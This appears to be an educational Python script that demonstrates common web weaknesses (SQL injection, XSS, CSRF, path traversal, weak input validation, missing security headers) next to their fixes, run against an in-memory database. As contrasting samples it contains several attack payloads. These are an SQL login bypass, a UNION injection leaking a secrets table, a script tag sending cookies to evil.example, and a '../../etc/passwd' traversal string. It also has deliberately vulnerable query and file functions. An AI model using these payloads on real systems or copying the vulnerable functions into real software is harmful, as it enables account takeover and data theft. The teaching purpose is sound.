"""Common web application weaknesses and their fixes, shown on a small in-memory SQLite database and pure functions.
Nothing here touches the network."""
import hmac, hashlib, html, os, secrets, sqlite3, posixpath, re, os
OUT = os.path.join(os.path.dirname(__file__), "..", "results"); lines = []
def say(s=""): print(s); lines.append(s)
db = sqlite3.connect(":memory:"); db.executescript("CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, pw_hash TEXT, role TEXT); CREATE TABLE secrets(id INTEGER, note TEXT);")
db.executemany("INSERT INTO users(name,pw_hash,role) VALUES (?,?,?)", [("alice", hashlib.sha256(b"alicepw").hexdigest(), "admin"), ("bob", hashlib.sha256(b"bobpw").hexdigest(), "user")]); db.execute("INSERT INTO secrets VALUES (1,'launch code 0000')"); db.commit()
H = lambda p: hashlib.sha256(p.encode()).hexdigest()

say("== 1. SQL injection ==")
def login_vulnerable(name, pw): return db.execute("SELECT name, role FROM users WHERE name = '%s' AND pw_hash = '%s'" % (name, H(pw))).fetchall()
def login_safe(name, pw): return db.execute("SELECT name, role FROM users WHERE name = ? AND pw_hash = ?", (name, H(pw))).fetchall()
attack = "alice' --"
say("Vulnerable query, normal login (bob, bobpw): %s" % login_vulnerable("bob", "bobpw"))
say("Vulnerable query, input %r with any password: %s   <- logged in as admin without the password" % (attack, login_vulnerable(attack, "wrong")))
say("Parameterised query, same input: %s" % login_safe(attack, "wrong"))
try: leak = db.execute("SELECT name FROM users WHERE name = '%s'" % "x' UNION SELECT note FROM secrets --").fetchall(); say("UNION injection against a string-built query leaks another table: %s" % leak)
except sqlite3.Error as e: say("error: %s" % e)
say("Fix: always use parameterised queries; never build SQL with string formatting. Also give the database account least privilege.")

say("\n== 2. Cross-site scripting (XSS) ==")
comment = '<script>fetch("//evil.example/?c="+document.cookie)</script>'
say("Unescaped output:  <p>%s</p>" % comment); say("Escaped output:    <p>%s</p>" % html.escape(comment))
say("Attribute context needs quotes escaped too: %s" % html.escape('" onmouseover="alert(1)', quote=True))
say("Fix: escape on output for the right context; set a Content-Security-Policy; mark session cookies HttpOnly and Secure.")

say("\n== 3. Cross-site request forgery (CSRF) tokens ==")
SESSION_SECRET = secrets.token_bytes(32)
def issue_token(session_id): return hmac.new(SESSION_SECRET, session_id.encode(), hashlib.sha256).hexdigest()
def check_token(session_id, token): return hmac.compare_digest(issue_token(session_id), token or "")
t = issue_token("session-123"); say("Form submitted with the right token: %s; with no token (forged cross-site request): %s; token from another session: %s" % (check_token("session-123", t), check_token("session-123", None), check_token("session-123", issue_token("session-999"))))
say("Fix: per-session CSRF tokens plus SameSite cookies.")

say("\n== 4. Path traversal ==")
BASE = "/srv/files"
def open_vulnerable(name): return posixpath.normpath(posixpath.join(BASE, name))
def open_safe(name):
    p = posixpath.normpath(posixpath.join(BASE, name)); return p if p.startswith(BASE + "/") else None
for n in ["report.pdf", "../../etc/passwd"]: say("request %-18r vulnerable resolves to %-22s safe resolves to %s" % (n, open_vulnerable(n), open_safe(n)))

say("\n== 5. Input validation (allow lists) ==")
checks = [("username", r"^[a-z0-9_]{3,16}$", ["lamia_01", "a", "bob; DROP TABLE users"]), ("bd mobile", r"^(\+?880|0)1[3-9]\d{8}$", ["01712345678", "12345", "+8801712345678"])]
for nm, rx, samples in checks: say("%-9s %s" % (nm, ", ".join("%r -> %s" % (s, "ok" if re.match(rx, s) else "rejected") for s in samples)))

say("\n== 6. Security headers checklist ==")
good = {"Strict-Transport-Security": "max-age=31536000; includeSubDomains", "Content-Security-Policy": "default-src 'self'", "X-Content-Type-Options": "nosniff", "X-Frame-Options": "DENY", "Referrer-Policy": "no-referrer"}
def audit(headers): return [h for h in good if h not in headers]
say("A response with only Content-Type set is missing: %s" % audit({"Content-Type": "text/html"})); say("A response with the recommended set is missing: %s" % audit(good))
open(os.path.join(OUT, "web_application_security_output.txt"), "w").write("\n".join(lines) + "\n")
